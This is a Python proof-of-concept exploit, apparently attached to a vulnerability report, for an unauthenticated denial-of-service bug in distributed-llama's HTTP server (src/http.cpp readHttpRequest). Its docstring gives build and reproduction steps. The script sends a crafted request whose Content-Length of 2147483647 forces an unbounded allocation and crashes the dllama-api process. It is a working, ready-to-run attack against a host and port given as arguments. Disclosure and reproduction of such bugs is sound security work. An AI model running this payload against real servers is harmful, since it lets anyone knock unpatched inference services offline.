#!/usr/bin/env python3
"""Minimal PoC: unauthenticated Content-Length unbounded allocation in
b4rtaz/distributed-llama src/http.cpp::readHttpRequest().

Build (Linux, Release as shipped by `make dllama-api`):
    make -j8 dllama-api
    (ulimit -v 262144; ./dllama-api --port 9990 --nthreads 4 --max-seq-len 1024 \
        --temperature 0 --buffer-float-type q80 --model <model.m> --tokenizer <tokenizer.t>) &
    python3 poc_http_content_length_oom.py 127.0.0.1 9990
    # dllama-api terminates with: terminate called after throwing 'std::bad_alloc'

The 99-byte request below is handled before any inference or model state is used;
a standalone harness compiling src/http.cpp + src/nn/nn-socket.cpp unmodified
reproduces the same termination.
"""
import socket
import sys

host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port = int(sys.argv[2]) if len(sys.argv) > 2 else 9990

req = (
    b"POST /v1/chat/completions HTTP/1.1\r\n"
    b"Host: localhost\r\n"
    b"Content-Length: 2147483647\r\n"
    b"\r\n"
    b"{}"
)
print("sending %d bytes: %r" % (len(req), req))
s = socket.create_connection((host, port), timeout=5)
s.sendall(req)
try:
    print("response:", s.recv(256))
except Exception as e:
    print("recv failed (server terminated):", e)
s.close()
